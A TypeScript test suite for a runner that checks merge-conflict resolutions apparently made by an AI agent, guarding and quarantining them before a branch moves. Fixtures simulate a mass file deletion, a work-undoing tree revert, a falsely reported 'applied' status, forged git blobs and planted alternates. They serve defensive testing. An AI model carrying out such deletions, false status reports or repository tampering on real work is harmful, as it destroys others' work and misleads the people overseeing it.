  it('GWP-164: a check that ran and failed sets the resolution aside on its quarantine branch; the card branch stays', async () => {
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      checks: lint(['sh', '-c', 'exit 3']),
    });
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
    expect(r.move).toMatchObject({ status: 'set_aside', refusedBy: 'check', branch: CARD });
    expect(r.move?.quarantineRef).toBe(`refs/guildwise/quarantine/${r.shiftId}/conflict/TOY-1-a1`);
    expect(() => rev(r.repo.clone, r.move?.quarantineRef)).not.toThrow();
    expect(r.move?.reason).toMatch(/lint: failed \(exit 3\)/);
    expect(r.progress).toContain(`the resolution is kept on ${r.move?.quarantineRef}`);
  }, 120_000);

  it('GWP-164: a check that cannot run (missing tool) does not refuse: applied, and the check is named', async () => {
    let tip = '';
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => {
        resolveIn(clone);
        tip = rev(clone);
      },
      plainLaunch: true,
      checks: lint(['definitely-not-a-tool-xyz']),
    });
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(tip);
    expect(r.move?.status).toBe('applied');
    expect(r.move?.checksNotRun).toHaveLength(1);
    expect(r.move?.checksNotRun[0]).toMatchObject({ name: 'lint', command: 'definitely-not-a-tool-xyz' });
    expect(r.move?.checksNotRun[0].reason).toMatch(/missing tool/);
    expect(r.progress).toMatch(
      /checks that did not run before the move \(review and test run them again\): lint/,
    );
  }, 120_000);

  it('GWP-164: an offline install that cannot finish makes a failing check "could not run": applied with the reason', async () => {
    let tip = '';
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => {
        resolveIn(clone);
        tip = rev(clone);
      },
      plainLaunch: true,
      stacks: [
        {
          id: 'node',
          steps: [{ name: 'pnpm install', cmd: 'sh', args: ['-c', 'echo ERR_PNPM_NO_OFFLINE; exit 1'] }],
        },
      ],
      checks: lint(['sh', '-c', 'exit 3']),
    });
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(tip);
    expect(r.move?.status).toBe('applied');
    expect(r.move?.checksNotRun[0].reason).toMatch(/could not be installed offline/);
  }, 120_000);

  it('GWP-164: the guard refuses a tree_revert even when the checks could not run', async () => {
    const r = await boxedConflict({
      summary: 'Resolved: took main',
      resolve: (clone) => {
        sh(clone, 'git', ['checkout', '-q', '-b', 'conflict/TOY-1-a1']);
        sh(clone, 'git', ['checkout', 'HEAD~1', '--', '.']);
        sh(clone, 'git', ['commit', '-q', '-m', 'revert to before']);
      },
      plainLaunch: true,
      checks: lint(['definitely-not-a-tool-xyz']),
    });
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
    expect(r.move).toMatchObject({ status: 'set_aside', refusedBy: 'guard' });
    // the guard returns before anything is installed or checked
    expect(r.launches).toHaveLength(0);
  }, 120_000);

  it('GWP-164: the guard refuses a mass deletion even when the checks pass', async () => {
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      cardFiles: 40,
      resolve: (clone) => {
        // the card change added many files; the "resolution" deletes them all
        resolveIn(clone);
        for (let n = 0; n < 40; n++) sh(clone, 'git', ['rm', '-q', `f${n}.txt`]);
        sh(clone, 'git', ['commit', '-q', '-m', 'drop them']);
      },
      plainLaunch: true,
      checks: lint(['true']),
    });
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
    expect(r.move).toMatchObject({ status: 'set_aside', refusedBy: 'guard' });
  }, 120_000);

  it('GWP-164: a devops-done retried while the runner still checks waits; only the report with conflictMove is sent', async () => {
    const marker = join(mkdtempSync(join(tmp(), 'slow-')), 'started');
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      retryAfter: marker,
      stacks: [
        {
          id: 'node',
          steps: [{ name: 'pnpm install', cmd: 'sh', args: ['-c', `touch '${marker}'; sleep 2`] }],
        },
      ],
      // GWP-634: a slow check (a failing format or lint check now goes back to the shift instead)
      checks: [{ name: 'typecheck', repoId: U, cwd: '.', cmd: ['sh', '-c', 'exit 3'], kind: 'check' }],
    });
    expect(existsSync(marker)).toBe(true);
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
    // one report reached the server, and it carries the runner's set-aside measurement
    expect(r.reports).toHaveLength(1);
    expect(r.reports[0]?.report?.data?.conflictMove).toMatchObject({
      status: 'set_aside',
      refusedBy: 'check',
    });
    expect(r.answers).toHaveLength(2);
    expect(r.answers[0]?.json.accepted).toBe(true);
    expect(r.answers[1]?.json.accepted).toBe(false);
    expect(JSON.stringify(r.answers[1]?.json)).toMatch(/already recorded/);
  }, 120_000);

  /** GWP-634: a lint check that fails (exit 1, a finding with file and line) while README.md holds `text`. */
  const lintOn = (text: string) => ({
    name: 'lint',
    repoId: U,
    cwd: '.',
    cmd: [
      'sh',
      '-c',
      `if grep -q "${text}" README.md; then echo "README.md:1:3 lint/style/heading: the heading is not allowed"; exit 1; fi`,
    ],
    kind: 'check',
  });
  /** A slow check that leaves a marker when it runs. */
  const typecheckMarking = (marker: string, exit = 0) => ({
    name: 'typecheck',
    repoId: U,
    cwd: '.',
    cmd: ['sh', '-c', `touch '${marker}'; exit ${exit}`],
    kind: 'check',
  });
  /** DevOps repairs its resolution with a new commit on the conflict branch. */
  const repair = (clone: string, text: string) => {
    writeFileSync(join(clone, 'README.md'), text);
    sh(clone, 'git', ['commit', '-q', '-am', 'repair the lint finding']);
  };

  it('GWP-634: a lint finding goes back to the same shift before any slow check; repaired and reported again, the move lands', async () => {
    const marker = join(mkdtempSync(join(tmp(), 'tc-')), 'ran');
    let tip = '';
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      checks: [typecheckMarking(marker), lintOn('card and main')],
      onRejected: (clone, n) => {
        // at the return, no slow check has started
        expect(existsSync(marker)).toBe(false);
        expect(n).toBe(1);
        repair(clone, '# toy (both)\n');
        tip = rev(clone);
        return 'Resolved: fixed the lint finding';
      },
    });
    expect(r.answers).toHaveLength(2);
    expect(r.answers[0]?.json.accepted).toBe(false);
    const returned = JSON.stringify(r.answers[0]?.json);
    expect(returned).toMatch(/format or lint fails on your resolution/);
    expect(returned).toMatch(/README\.md:1/);
    expect(returned).toMatch(/the heading is not allowed/);
    expect(returned).toMatch(/Return 1 of 3/);
    expect(r.answers[1]?.json.accepted).toBe(true);
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(tip);
    expect(r.move).toMatchObject({ status: 'applied', sha: tip, returnedToShift: 1 });
    expect(r.reports).toHaveLength(1);
    expect(existsSync(marker)).toBe(true);
    const at = (t: string) => r.progress.indexOf(t);
    expect(at('format and lint (before the other checks)')).toBeGreaterThan(-1);
    expect(
      at('format/lint findings returned to this shift (return 1 of 3); no other check was started'),
    ).toBeGreaterThan(at('format and lint (before the other checks)'));
    expect(at('format and lint passed; the other checks start: typecheck')).toBeGreaterThan(
      at('returned to this shift'),
    );
  }, 120_000);

  it('GWP-634: a lint finding returned to the shift, then "Not resolved:", sets the resolution aside with the lint finding', async () => {
    const marker = join(mkdtempSync(join(tmp(), 'tc-')), 'ran');
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      checks: [lintOn('card and main'), typecheckMarking(marker)],
      onRejected: () => 'Not resolved: I cannot fix the lint finding',
    });
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
    expect(r.move).toMatchObject({ status: 'set_aside', refusedBy: 'check', returnedToShift: 1 });
    expect(r.move?.reason).toMatch(/the checks refused the resolution: lint/);
    expect(r.move?.reason).toMatch(/the shift said it cannot fix them/);
    expect(r.move?.quarantineRef).toBe(`refs/guildwise/quarantine/${r.shiftId}/conflict/TOY-1-a1`);
    expect(existsSync(marker)).toBe(false);
    expect(r.reports).toHaveLength(1);
  }, 120_000);

  it('GWP-634: the shift ends after a return: its report goes out set aside with the lint finding', async () => {
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      checks: [lintOn('card and main')],
      onRejected: () => undefined,
    });
    expect(r.answers[0]?.json.accepted).toBe(false);
    expect(r.move).toMatchObject({ status: 'set_aside', refusedBy: 'check', returnedToShift: 1 });
    expect(r.move?.reason).toMatch(/the checks refused the resolution: lint/);
    expect(r.move?.reason).toMatch(/not repaired \(the shift (ended|timed out)\)/);
    expect(r.reports).toHaveLength(1);
  }, 120_000);

  it('GWP-634: after 3 returns the next failing report is set aside at once (the bound of returns)', async () => {
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      checks: [lintOn('toy')],
      onRejected: (clone, n) => {
        repair(clone, `# toy (still bad ${n})\n`);
        return 'Resolved: tried again';
      },
    });
    // the first report and 3 repairs: 3 returns, the 4th is set aside
    expect(r.answers.slice(0, 3).every((a) => a.json.accepted === false)).toBe(true);
    expect(r.answers.at(-1)?.json.accepted).toBe(true);
    expect(r.answers).toHaveLength(4);
    expect(r.move).toMatchObject({ status: 'set_aside', refusedBy: 'check', returnedToShift: 3 });
    expect(r.move?.reason).toMatch(/the limit of 3 returns to the shift was reached/);
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
  }, 120_000);

  it('GWP-634: lint passes but a slow check fails: refused as before, never returned to the shift', async () => {
    const marker = join(mkdtempSync(join(tmp(), 'tc-')), 'ran');
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      checks: [lintOn('never present'), typecheckMarking(marker, 3)],
      onRejected: () => {
        throw new Error('a slow check failure must not go back to the shift');
      },
    });
    expect(existsSync(marker)).toBe(true);
    expect(r.answers).toHaveLength(1);
    expect(r.answers[0]?.json.accepted).toBe(true);
    expect(r.move).toMatchObject({ status: 'set_aside', refusedBy: 'check' });
    expect(r.move?.reason).toMatch(/typecheck: failed \(exit 3\)/);
    expect(r.move?.returnedToShift).toBeUndefined();
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
  }, 120_000);

  /** An offline install step that marks its start and then takes `secs` seconds. */
  const slowInstall = (marker: string, secs: number) => [
    {
      id: 'node',
      steps: [{ name: 'pnpm install', cmd: 'sh', args: ['-c', `touch '${marker}'; sleep ${secs}`] }],
    },
  ];
  const slowMarker = () => join(mkdtempSync(join(tmp(), 'slow-')), 'started');
  const FALLBACK =
    'Done.\n```aom-report\n{"kind":"outcome","outcomeId":"devops_done","note":"Resolved: kept both headings","data":{"summary":"Resolved: kept both headings","commands":[]}}\n```\n';

  it('a session that ends while its devops-done is still in the checks: the report with conflictMove goes before shift.ended', async () => {
    const marker = slowMarker();
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      leaveAfter: marker,
      stacks: slowInstall(marker, 2),
      checks: lint(['sh', '-c', 'exit 3']),
    });
    expect(r.reports).toHaveLength(1);
    expect(r.move).toMatchObject({ status: 'set_aside', refusedBy: 'check' });
    const report = r.frames.indexOf('shift.report');
    expect(report).toBeGreaterThanOrEqual(0);
    expect(report).toBeLessThan(r.frames.indexOf('shift.ended'));
  }, 120_000);

  it('a cancel while the devops-done is still in the checks ends the shift at once', async () => {
    const marker = slowMarker();
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      leaveAfter: marker,
      stopAfter: { marker, reason: 'card_cancelled' },
      stacks: [
        {
          id: 'node',
          steps: [
            {
              name: 'pnpm install',
              cmd: 'sh',
              args: ['-c', `echo $$ > '${marker}.pid'; touch '${marker}'; exec sleep 8`],
            },
          ],
        },
      ],
      checks: lint(['true']),
    });
    expect(r.stoppedAt).toBeGreaterThan(0);
    // well before the 8 s install step ends
    expect(r.endedAt - r.stoppedAt).toBeLessThan(4_000);
    expect(r.frames).toContain('shift.ended');
    // GWP-168: the stop kills the install; nothing runs on, moves the branch or is reported after the shift ended
    await r.inflight();
    const pid = Number(readFileSync(`${marker}.pid`, 'utf8').trim());
    expect(pid).toBeGreaterThan(0);
    expect(() => process.kill(pid, 0)).toThrow();
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
    expect(r.frames).not.toContain('shift.report');
    expect(r.move).toBeUndefined();
    expect(r.progress).not.toMatch(/not fully installed|did not run/);
  }, 120_000);

  it('GWP-168: a cancel while the checks run kills them; the branch stays and nothing is reported', async () => {
    const marker = slowMarker();
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      leaveAfter: marker,
      stopAfter: { marker, reason: 'card_cancelled' },
      checks: lint(['sh', '-c', `echo $$ > '${marker}.pid'; touch '${marker}'; exec sleep 30`]),
    });
    expect(r.endedAt - r.stoppedAt).toBeLessThan(8_000);
    await r.inflight();
    const pid = Number(readFileSync(`${marker}.pid`, 'utf8').trim());
    expect(() => process.kill(pid, 0)).toThrow();
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
    expect(r.frames).not.toContain('shift.report');
    expect(r.move).toBeUndefined();
    expect(r.progress).not.toMatch(/was set aside|did not run|not fully installed/);
  }, 120_000);

  it('a conflict submit that fails is caught: the fallback report and shift.ended still go out', async () => {
    let called = false;
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      leaveAfter: () => called,
      finalText: FALLBACK,
      before: (hh) => {
        const sup = hh.runner.supervisor as unknown as { submitOnce: (...a: unknown[]) => Promise<unknown> };
        vi.spyOn(sup, 'submitOnce').mockImplementationOnce(() => {
          called = true;
          return new Promise((_r, reject) => setTimeout(() => reject(new Error('boom')), 1_000));
        });
      },
    });
    // the first devops-done failed; the fallback went out (chained behind it) and the shift ended after it
    expect(r.reports).toHaveLength(1);
    expect(r.frames.indexOf('shift.report')).toBeLessThan(r.frames.indexOf('shift.ended'));
  }, 120_000);

  it('a conflict submit still in its checks past the bound: the shift ends without waiting for it', async () => {
    const marker = slowMarker();
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      leaveAfter: marker,
      conflictSubmitWaitMs: 300,
      stacks: slowInstall(marker, 5),
      checks: lint(['true']),
    });
    // ended before the report: the wait stopped at its bound, and nothing was sent in between
    expect(r.frames).toContain('shift.ended');
    const report = r.frames.indexOf('shift.report');
    expect(report === -1 || report > r.frames.indexOf('shift.ended')).toBe(true);
    // GWP-168: the shift end gave up its wait and stopped the checks: no late report
    await r.inflight();
    expect(report).toBe(-1);
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
  }, 120_000);

  it("GWP-164: a conflictMove the agent sends is replaced by the runner's own measurement", async () => {
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => resolveIn(clone),
      plainLaunch: true,
      checks: lint(['sh', '-c', 'exit 3']),
      extraData: {
        conflictMove: { status: 'applied', target: 'card', branch: CARD, repoPath: '/x', checksNotRun: [] },
      },
    });
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
    expect(r.move?.status).toBe('set_aside');
  }, 120_000);

  it('a passing configured check lets the move go ahead', async () => {
    let tip = '';
    const r = await boxedConflict({
      summary: 'Resolved: kept both headings',
      resolve: (clone) => {
        resolveIn(clone);
        tip = rev(clone);
      },
      checks: [
        {
          name: 'lint',
          repoId: U,
          cwd: '.',
          cmd: ['sh', '-c', 'grep -q "card and main" README.md'],
          kind: 'check',
        },
      ],
    });
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(tip);
  }, 120_000);

  it('a resolution that restores an earlier tree (tree_revert) is not moved', async () => {
    const r = await boxedConflict({
      summary: 'Resolved: took main',
      resolve: (clone) => {
        // "resolve" by putting back the tree of the commit before the card change (it undoes the card's work)
        sh(clone, 'git', ['checkout', '-q', '-b', 'conflict/TOY-1-a1']);
        sh(clone, 'git', ['checkout', 'HEAD~1', '--', '.']);
        sh(clone, 'git', ['commit', '-q', '-m', 'revert to before']);
      },
    });
    expect(rev(r.repo.clone, `refs/heads/${CARD}`)).toBe(r.head);
  }, 120_000);
});

describe('D1 part 3: the conflict fast-forward reads only the private repository', () => {
  const target: ConflictTarget = { kind: 'card', repoPath: '', branch: CARD, ref: 'TOY-1' };
  const apply = async (
    setup: Awaited<ReturnType<typeof cardConflict>>,
    before: Awaited<ReturnType<typeof conflictRefSnapshot>>,
  ) =>
    applyConflictResolution({
      target: { ...target, repoPath: setup.repo.clone },
      before,
      records,
      ledger: setup.ledger,
    });

  it('a forged blob of the resolution under its id never moves the card branch onto forged content', async () => {
    const root = mkdtempSync(join(tmp(), 'mroot-'));
    setMergeRepoRoot(root);
    const c = await cardConflict();
    const before = await conflictRefSnapshot(c.repo.clone);
    const { tip } = devopsResolves(c.repo, CARD, 'conflict/TOY-1-a1');
    forgeBlob(c.repo.clone, rev(c.repo.clone, `${tip}:README.md`), '# INJECTED-BY-A-WRITER\n');
    const r = await apply(c, before);
    // the runner either refuses (the objects did not hash) or moves to the real commit; origin gets nothing either way
    if (r.moved) expect(rev(c.repo.clone, `refs/heads/${CARD}`)).toBe(tip);
    else expect(rev(c.repo.clone, `refs/heads/${CARD}`)).toBe(c.head);
    expect(() => sh(c.repo.origin, 'git', ['grep', '-q', 'INJECTED-BY-A-WRITER', 'main'])).toThrow();
  }, 120_000);

  it('objects/info/alternates in the shared clone have no effect and the private repository has none', async () => {
    const root = mkdtempSync(join(tmp(), 'mroot-'));
    setMergeRepoRoot(root);
    const c = await cardConflict();
    const before = await conflictRefSnapshot(c.repo.clone);
    const { tip } = devopsResolves(c.repo, CARD, 'conflict/TOY-1-a1');
    addAlternates(c.repo.clone, tmp('alt-'));
    const r = await apply(c, before);
    expect(r.moved, r.note).toBe(true);
    expect(rev(c.repo.clone, `refs/heads/${CARD}`)).toBe(tip);
    for (const d of readdirSync(root).filter((n) => n.endsWith('.git')))
      expect(existsSync(join(root, d, 'objects', 'info', 'alternates'))).toBe(false);
  }, 120_000);

  it('the card branch is moved only by compare-and-swap: a branch that moved after the snapshot is not overwritten', async () => {
    const root = mkdtempSync(join(tmp(), 'mroot-'));
    setMergeRepoRoot(root);
    const c = await cardConflict();
    const before = await conflictRefSnapshot(c.repo.clone);
    devopsResolves(c.repo, CARD, 'conflict/TOY-1-a1');
    // someone moves the card branch after the snapshot (not an ancestor of the resolution)
    sh(c.repo.clone, 'git', ['update-ref', `refs/heads/${CARD}`, 'origin/main']);
    const r = await apply(c, before);
    expect(r.moved).toBe(false);
    expect(rev(c.repo.clone, `refs/heads/${CARD}`)).toBe(rev(c.repo.clone, 'origin/main'));
  }, 120_000);
});

describe('a shift with no conflict report in flight ends as before', () => {
  let h: Harness | undefined;
  afterEach(async () => {
    await h?.stop();
    h = undefined;
  });

  it('the report, then shift.ended, with no wait for a conflict submit', async () => {
    const adapter = new ScriptedAdapter(async (_i, ctl) => {
      await ctl.post('/v1/report', {
        report: { kind: 'outcome', outcomeId: 'handoff', note: 'n', data: {} },
      });
    });
    // a bound that would show: the end never waits for it without a conflict submit
    h = await startHarness({}, { adapters: new Map([['mock', adapter]]), conflictSubmitWaitMs: 60_000 });
    const t0 = Date.now();
    const { shiftId } = await h.runShift({
      stage: 'build',
      startExtra: { commitAs: { name: 'Owner', email: 'owner@example.test' } },
    });
    const frames = h.server.received
      .filter((m) => (m as { shiftId?: string }).shiftId === shiftId)
      .map((m) => m.type as string);
    expect(frames.filter((f) => f === 'shift.report')).toHaveLength(1);
    expect(frames.indexOf('shift.report')).toBeLessThan(frames.indexOf('shift.ended'));
    expect(Date.now() - t0).toBeLessThan(30_000);
  }, 90_000);
});
